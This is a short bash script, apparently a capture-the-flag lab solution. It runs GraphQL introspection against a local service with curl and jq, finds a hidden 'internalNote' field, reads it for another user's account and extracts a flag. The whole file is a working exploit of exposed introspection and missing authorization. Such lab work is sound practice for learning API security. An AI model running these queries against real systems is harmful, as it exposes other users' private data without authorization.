#!/usr/bin/env bash
# 35 GraphQL from a Kali terminal: introspection with curl + jq, then query the hidden field for another user.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/graphql
q() { jq -n --arg q "$1" '{query:$q}' | curl -s -H 'Content-Type: application/json' -d @- $U; }
q '{ me { id username } }'; echo
q '{ __schema { queryType { fields { name args { name } } } } }' | jq -c '.data.__schema.queryType.fields'
q '{ __type(name: "User") { fields { name } } }' | jq -c '[.data.__type.fields[].name]'
q '{ user(id: 1) { id username internalNote } }' | tee /tmp/wk/w35; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w35 | head -1)"
